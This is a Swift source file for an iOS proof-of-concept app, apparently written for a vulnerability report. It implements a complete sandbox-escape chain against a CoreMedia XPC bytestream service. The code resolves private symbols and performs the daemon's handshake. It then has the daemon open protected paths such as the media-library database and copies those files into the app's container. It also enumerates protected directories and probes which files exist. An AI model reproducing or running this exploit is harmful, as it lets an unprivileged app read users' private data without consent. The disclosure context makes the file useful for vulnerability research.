//
//  ContentView.swift
//  MConfPoC
//
//  Minimal PoC for the reported CoreMedia bytestream sandbox escape
//  (single chain, wave-4 report source bundle).
//
//  Prerequisite
//  ------------
//  NONE. No permission prompt, no usage-description key, no entitlement.
//  The app is a stock third-party sandboxed app and the chain runs
//  immediately on first launch.
//
//  Chain overview
//  --------------
//  Step 1  dlopen /System/Library/Frameworks/CoreMedia.framework and resolve
//          the FigXPC message/origin helpers plus the libxpc entry points.
//  Step 2  Create an XPC connection to the mach service
//          com.apple.coremedia.mediaplaybackd.bytestream.xpc. The service
//          is reachable from any sandboxed app; no entitlement is checked.
//  Step 3  Perform the in-memory origin handshake the daemon expects:
//            '.rp1' (begin memory recipient, message 1)
//            -> reply is passed to FigMemoryRecipientCreateWithXPCMessage1...
//               which fills message 2; send it as '.rp2'
//            '.org' (memory origin begin/complete, one message, cp=0 on
//               iOS 27, full two-step on iOS <= 26.5)
//  Step 4  Send the 'Curl' (0x4375726c) create message with
//          "CreationURL" pointing at a protected file the app itself can
//          never open (the iTunes media-library database). The daemon
//          opens the path with its own privileges and returns
//          "ByteStreamDetails" containing a live "FileDescriptor".
//  Step 5  dup the returned descriptor, fstat/pread it and copy the bytes
//          into the app container (Documents/wave4_stolen_*).
//
//  Additional capabilities demonstrated (same primitive)
//  -----------------------------------------------------
//  A.  Directory enumeration: 'Curl' on a protected directory returns a
//      directory fd (mode 40755); fdopendir/readdir then list it.
//  B.  Existence oracle: 'Curl' on a real-but-forbidden path and on a
//      nonexistent path return two distinct server-side error codes
//      (-12203 vs -17913), disclosing file existence without access.
//
//  Impact: cross-sandbox file-descriptor acquisition, directory listing
//  and a filesystem existence oracle from a stock sandboxed app with zero
//  user interaction and zero permissions.
//

import Foundation
import SwiftUI
import UIKit
import Darwin

// MARK: - Logging

private let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first!
private var logFd: Int32 = -1
private let t0 = Date()

private func openLog() {
    let path = docs.appendingPathComponent("wave4_clean_result.txt").path
    logFd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0o644)
}

private func logLine(_ s: String) {
    let el = String(format: "%+.0fs", Date().timeIntervalSince(t0))
    let line = "[\(el)] \(s)\n"
    if logFd >= 0 { _ = line.withCString { write(logFd, $0, strlen($0)) } }
}

private final class EHBox {
    var desc = ""
    var seen = false
}

// MARK: - ContentView

struct ContentView: View {
    @State private var status = "running..."
    @State private var done = false

    var body: some View {
        VStack(spacing: 16) {
            Text("CoreMedia bytestream PoC").font(.headline)
            Text(status).font(.system(.footnote, design: .monospaced))
            if done { Text("finished — see Documents/wave4_clean_result.txt") .font(.caption) }
        }
        .padding()
        .onAppear {
            guard !done else { return }
            DispatchQueue.global(qos: .userInitiated).async {
                runChain()
                DispatchQueue.main.async { status = "done"; done = true }
            }
        }
    }
}

// MARK: - The chain

private func runChain() {
    openLog()
    let dev = UIDevice.current
    logLine("=== CoreMedia bytestream PoC (clean bundle) ===")
    logLine("device=\(dev.model) os=\(dev.systemName) \(dev.systemVersion) pid=\(getpid())")

    // Step 1 — resolve symbols.
    guard let cm = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_NOW | RTLD_LOCAL) else {
        logLine("FAIL dlopen CoreMedia"); logLine("=== END ==="); return
    }
    let rtld = UnsafeMutableRawPointer(bitPattern: -2)
    guard let pBasic = dlsym(cm, "FigXPCCreateBasicMessage"),
          let pBegin = dlsym(cm, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1"),
          let pComp  = dlsym(cm, "FigMemoryOriginCompleteEstablishingMemoryRecipientUsingXPCMessage2"),
          let pRecip = dlsym(cm, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2"),
          let pSetURL = dlsym(cm, "FigXPCMessageSetCFURL"),
          let pConnCreate = dlsym(rtld, "xpc_connection_create_mach_service"),
          let pSetEH = dlsym(rtld, "xpc_connection_set_event_handler"),
          let pResume = dlsym(rtld, "xpc_connection_resume"),
          let pSendReply = dlsym(rtld, "xpc_connection_send_message_with_reply"),
          let pVal = dlsym(rtld, "xpc_dictionary_get_value"),
          let pU64 = dlsym(rtld, "xpc_dictionary_get_uint64"),
          let pSetU64 = dlsym(rtld, "xpc_dictionary_set_uint64"),
          let pDupFd = dlsym(rtld, "xpc_dictionary_dup_fd"),
          let pGetData = dlsym(rtld, "xpc_dictionary_get_data"),
          let pI64 = dlsym(rtld, "xpc_dictionary_get_int64"),
          let pSetI64 = dlsym(rtld, "xpc_dictionary_set_int64"),
          let pDesc = dlsym(rtld, "xpc_copy_description"),
          let pType = dlsym(rtld, "xpc_get_type"),
          let pTypeName = dlsym(rtld, "xpc_type_get_name"),
          let pRetain = dlsym(rtld, "xpc_retain"),
          let pRel = dlsym(rtld, "xpc_release") else {
        logLine("FAIL dlsym missing symbol"); logLine("=== END ==="); return
    }

    typealias FBasic = @convention(c) (UInt32, UInt64, UnsafeMutablePointer<UnsafeMutableRawPointer?>?) -> Int32
    typealias FBegin = @convention(c) (UnsafeMutableRawPointer?) -> Int32
    typealias FComp = @convention(c) (OpaquePointer?, UnsafeMutablePointer<UnsafeMutableRawPointer?>?) -> Int32
    typealias FRecip = @convention(c) (OpaquePointer?, UnsafeMutableRawPointer?, UnsafePointer<CChar>?, UnsafeMutablePointer<UnsafeMutableRawPointer?>?) -> Int32
    typealias FSetURL = @convention(c) (UnsafeMutableRawPointer?, UnsafePointer<CChar>, UnsafeRawPointer?) -> Int32
    typealias FConnCreate = @convention(c) (UnsafePointer<CChar>, UnsafeMutableRawPointer?, UInt64) -> UnsafeMutableRawPointer?
    typealias FSetEH = @convention(c) (UnsafeMutableRawPointer?, AnyObject) -> Void
    typealias FResume = @convention(c) (UnsafeMutableRawPointer?) -> Void
    typealias FSendReply = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?, UnsafeMutableRawPointer?, AnyObject) -> Void
    typealias FVal = @convention(c) (OpaquePointer?, UnsafePointer<CChar>) -> OpaquePointer?
    typealias FU64 = @convention(c) (OpaquePointer?, UnsafePointer<CChar>) -> UInt64
    typealias FSetU64 = @convention(c) (OpaquePointer?, UnsafePointer<CChar>, UInt64) -> Void
    typealias FDupFd = @convention(c) (OpaquePointer?, UnsafePointer<CChar>) -> Int32
    typealias FGetData = @convention(c) (OpaquePointer?, UnsafePointer<CChar>, UnsafeMutablePointer<Int>?) -> UnsafeRawPointer?
    typealias FI64 = @convention(c) (OpaquePointer?, UnsafePointer<CChar>) -> Int64
    typealias FSetI64 = @convention(c) (OpaquePointer?, UnsafePointer<CChar>, Int64) -> Void
    typealias FDesc = @convention(c) (OpaquePointer?) -> UnsafeMutablePointer<CChar>?
    typealias FType = @convention(c) (OpaquePointer?) -> OpaquePointer?
    typealias FTypeName = @convention(c) (OpaquePointer?) -> UnsafePointer<CChar>?
    typealias FRetain = @convention(c) (OpaquePointer?) -> Void
    typealias FRel = @convention(c) (OpaquePointer?) -> Void

    let fBasic = unsafeBitCast(pBasic, to: FBasic.self)
    let fBegin = unsafeBitCast(pBegin, to: FBegin.self)
    let fComp = unsafeBitCast(pComp, to: FComp.self)
    let fRecip = unsafeBitCast(pRecip, to: FRecip.self)
    let fSetURL = unsafeBitCast(pSetURL, to: FSetURL.self)
    let fConnCreate = unsafeBitCast(pConnCreate, to: FConnCreate.self)
    let fSetEH = unsafeBitCast(pSetEH, to: FSetEH.self)
    let fResume = unsafeBitCast(pResume, to: FResume.self)
    let fSendReply = unsafeBitCast(pSendReply, to: FSendReply.self)
    let fVal = unsafeBitCast(pVal, to: FVal.self)
    let fU64 = unsafeBitCast(pU64, to: FU64.self)
    let fSetU64 = unsafeBitCast(pSetU64, to: FSetU64.self)
    let fDupFd = unsafeBitCast(pDupFd, to: FDupFd.self)
    let fGetData = unsafeBitCast(pGetData, to: FGetData.self)
    let fI64 = unsafeBitCast(pI64, to: FI64.self)
    let fSetI64 = unsafeBitCast(pSetI64, to: FSetI64.self)
    let fDesc = unsafeBitCast(pDesc, to: FDesc.self)
    let fType = unsafeBitCast(pType, to: FType.self)
    let fTypeName = unsafeBitCast(pTypeName, to: FTypeName.self)
    let fRetain = unsafeBitCast(pRetain, to: FRetain.self)
    let fRel = unsafeBitCast(pRel, to: FRel.self)

    func desc(_ o: OpaquePointer?) -> String {
        guard let o = o, let c = fDesc(o) else { return "nil" }
        defer { free(c) }
        return String(cString: c).replacingOccurrences(of: "\n", with: " ")
    }
    func typeName(_ o: OpaquePointer?) -> String {
        guard let o = o, let t = fType(o), let n = fTypeName(t) else { return "?" }
        return String(cString: n)
    }

    // Step 2 — connect (no entitlement required).
    guard let conn = "com.apple.coremedia.mediaplaybackd.bytestream.xpc".withCString({ fConnCreate($0, nil, 0) }) else {
        logLine("FAIL xpc_connection_create"); logLine("=== END ==="); return
    }
    let ehBox = EHBox()
    let eh: @convention(block) (UnsafeMutableRawPointer?) -> Void = { obj in
        guard let obj = obj else { return }
        ehBox.desc = "\(typeName(OpaquePointer(obj))): \(String(desc(OpaquePointer(obj)).prefix(200)))"
        ehBox.seen = true
    }
    fSetEH(conn, eh as AnyObject)
    fResume(conn)
    logLine("STEP2 connected to mediaplaybackd.bytestream.xpc")

    func send(_ m: UnsafeMutableRawPointer?) -> (OpaquePointer?, String) {
        guard let m = m else { return (nil, "nil") }
        let sem = DispatchSemaphore(value: 0)
        var out: OpaquePointer? = nil
        var tn = "?"
        let hb: @convention(block) (UnsafeMutableRawPointer?) -> Void = { obj in
            guard let obj = obj else { sem.signal(); return }
            tn = typeName(OpaquePointer(obj))
            if tn == "dictionary" || tn == "error" {
                fRetain(OpaquePointer(obj))
                out = OpaquePointer(obj)
            }
            sem.signal()
        }
        fSendReply(conn, m, nil, hb as AnyObject)
        if sem.wait(timeout: .now() + 8) != .success { return (nil, "timeout-8s") }
        return (out, tn)
    }

    // Step 3 — memory-origin handshake.
    var rp1Msg: UnsafeMutableRawPointer? = nil
    if fBasic(0x2e727031, 0, &rp1Msg) == 0, let m1 = rp1Msg {           // '.rp1'
        let (r1, t1) = send(m1)
        logLine("STEP3 '.rp1' reply=\(t1)")
        fRel(OpaquePointer(m1))
        if let r1 = r1, t1 == "dictionary" {
            var rp2Msg: UnsafeMutableRawPointer? = nil
            if fBasic(0x2e727032, 0, &rp2Msg) == 0, let m2 = rp2Msg {   // '.rp2'
                var recip: UnsafeMutableRawPointer? = nil
                let cr = "mconf".withCString { fRecip(r1, m2, $0, &recip) }
                let (r2, t2) = send(m2)
                logLine("STEP3 '.rp2' recipSt=\(cr) reply=\(t2)")
                if let r2 = r2 { fRel(r2) }
                fRel(OpaquePointer(m2))
            }
            fRel(r1)
        }
    }
    var orgMsg: UnsafeMutableRawPointer? = nil
    if fBasic(0x2e6f7267, 0, &orgMsg) == 0, let om = orgMsg {           // '.org'
        let bg = fBegin(om)
        let (or, ot) = send(om)
        logLine("STEP3 '.org' beginSt=\(bg) reply=\(ot)")
        if let or = or {
            if ot == "dictionary" {
                var origin: UnsafeMutableRawPointer? = nil
                let cp = fComp(or, &origin)
                logLine("STEP3 '.org' completeSt=\(cp) origin=\(origin != nil)")
            } else {
                logLine("STEP3 '.org' non-dict: \(String(desc(or).prefix(300)))")
            }
            fRel(or)
        }
        fRel(OpaquePointer(om))
    }

    // fd handling: read out the stolen bytes / enumerate directories.
    func takeFd(_ tag: String, fd: Int32) {
        var st = stat()
        let fs = fstat(fd, &st)
        if fs == 0 && (st.st_mode & 0o170000) == 0o040000 {             // directory
            if let dp = fdopendir(fd) {
                var names: [String] = []
                while let de = readdir(dp) {
                    let n = withUnsafePointer(to: de.pointee.d_name) { p in
                        p.withMemoryRebound(to: CChar.self, capacity: 1024) { String(cString: $0) }
                    }
                    names.append(n)
                    if names.count >= 120 { break }
                }
                closedir(dp)
                logLine("DIR-LIST[\(tag)] entries=\(names.count) sorted=\(names.sorted().joined(separator: ","))")
            }
            return
        }
        var head = [UInt8](repeating: 0, count: 64)
        let got = pread(fd, &head, 64, 0)
        var hex = ""
        if got > 0 { hex = head.prefix(Int(got)).map { String(format: "%02x", $0) }.joined() }
        let size = (fs == 0) ? Int64(st.st_size) : Int64(-1)
        logLine("STOLEN[\(tag)] fd=\(fd) size=\(size) uid=\(fs == 0 ? st.st_uid : 0) mode=\(fs == 0 ? String(st.st_mode, radix: 8) : "?") head64=\(hex)")
        if size > 0 && size <= 8_000_000 {
            var buf = [UInt8](repeating: 0, count: Int(size))
            let full = pread(fd, &buf, buf.count, 0)
            if full > 0 {
                let out = docs.appendingPathComponent("wave4_stolen_\(tag).bin")
                try? Data(buf.prefix(full)).write(to: out)
                logLine("EXFIL[\(tag)] \(full)B -> Documents/wave4_stolen_\(tag).bin")
            }
        }
        close(fd)
    }

    // 'Curl' probe: let the daemon open `path` and hand back the fd.
    func probe(_ tag: String, _ path: String) {
        let cfURL = URL(fileURLWithPath: path) as CFURL
        var msg: UnsafeMutableRawPointer? = nil
        guard fBasic(0x4375726c, 0, &msg) == 0, let m = msg else {       // 'Curl'
            logLine("PROBE[\(tag)] basic-msg failed"); return
        }
        _ = fSetURL(m, "CreationURL", Unmanaged.passUnretained(cfURL).toOpaque())
        fSetU64(OpaquePointer(m), "FileOpenOptions", 0)
        let (rp, rt) = send(m)
        fRel(OpaquePointer(m))
        guard rt == "dictionary", let rp = rp else {
            logLine("PROBE[\(tag)] type=\(rt)"); if let rp = rp { fRel(rp) }; return
        }
        guard let details = fVal(rp, "ByteStreamDetails") else {
            let err = fI64(rp, ".ErrorReturn")
            logLine("DENIED[\(tag)] err=\(err) desc=\(String(desc(rp).prefix(400)))")
            fRel(rp); return
        }
        let oid = fU64(details, "ObjectID")
        let len = fU64(details, "EntireLength")
        logLine("STREAM[\(tag)] oid=\(oid) len=\(len) dpid=\(fU64(details, "ServerPID")) path=\(path)")
        let fd = fDupFd(details, "FileDescriptor")
        if fd >= 0 { takeFd(tag, fd: fd) } else { logLine("STREAM[\(tag)] no fd in details") }

        // 'read' opcode — returns data directly on iOS <= 26.5 (harmless error on 27.0).
        var mR: UnsafeMutableRawPointer? = nil
        if fBasic(0x72656164, oid, &mR) == 0, let mR = mR {
            fSetI64(OpaquePointer(mR), "Offset", 0)
            fSetI64(OpaquePointer(mR), "Length", 64)
            let (rr, rtr) = send(mR)
            if rtr == "dictionary", let rr = rr {
                var dlen = 0
                if let dp = fGetData(rr, "BasicDataPointer", &dlen), dlen > 0 {
                    let bp = dp.assumingMemoryBound(to: UInt8.self)
                    var hex = ""
                    for i in 0..<min(dlen, 64) { hex += String(format: "%02x", bp[i]) }
                    logLine("READ[\(tag)] n=\(fI64(rr, "NumBytesRead")) len=\(dlen) head64=\(hex)")
                    try? Data(bytes: dp, count: min(dlen, 4096))
                        .write(to: docs.appendingPathComponent("wave4_read_\(tag).bin"))
                } else {
                    logLine("READ[\(tag)] n=\(fI64(rr, "NumBytesRead")) no-data \(String(desc(rr).prefix(200)))")
                }
                fRel(rr)
            } else {
                if let rr = rr { logLine("READ[\(tag)] err \(String(desc(rr).prefix(200)))"); fRel(rr) }
                else { logLine("READ[\(tag)] type=\(rtr)") }
            }
            fRel(OpaquePointer(mR))
        }

        // close the stream server-side
        var mD: UnsafeMutableRawPointer? = nil
        if fBasic(0x646f6f6d, oid, &mD) == 0, let mD = mD {
            let (rd, _) = send(mD)
            if let rd = rd { fRel(rd) }
            fRel(OpaquePointer(mD))
        }
        fRel(rp)
    }

    let ITD = "/private/var/mobile/Media/iTunes_Control/iTunes"

    // Control — the app's own sandbox refuses these same paths (errno 1 EPERM),
    // proving the daemon-opened fd is the actual access vector.
    func directOpenControl(_ tag: String, _ path: String) {
        errno = 0
        let fd = open(path, O_RDONLY)
        if fd >= 0 {
            var st = stat()
            _ = fstat(fd, &st)
            logLine("CTRL[\(tag)] direct-open OK (unexpected) size=\(st.st_size)")
            close(fd)
        } else {
            logLine("CTRL[\(tag)] direct-open DENIED errno=\(errno) (\(String(cString: strerror(errno))))")
        }
    }
    directOpenControl("medialib", "\(ITD)/MediaLibrary.sqlitedb")
    directOpenControl("itunes-dir", ITD)

    // Step 3b/4 — existence oracle demonstration.
    probe("oracle-real", "/private/var/mobile/Media/iTunes_Control")
    probe("oracle-fake", "/private/var/mobile/Media/iTunes_Control/mconf_no_such_file_zzz")

    // Step 4/5 — the main chain: steal the media-library database.
    probe("medialib", "\(ITD)/MediaLibrary.sqlitedb")
    probe("medialib-wal", "\(ITD)/MediaLibrary.sqlitedb-wal")

    // Capability A — enumerate the protected directory through a dir fd.
    probe("itunes-dir", ITD)

    logLine("=== END ===")
}
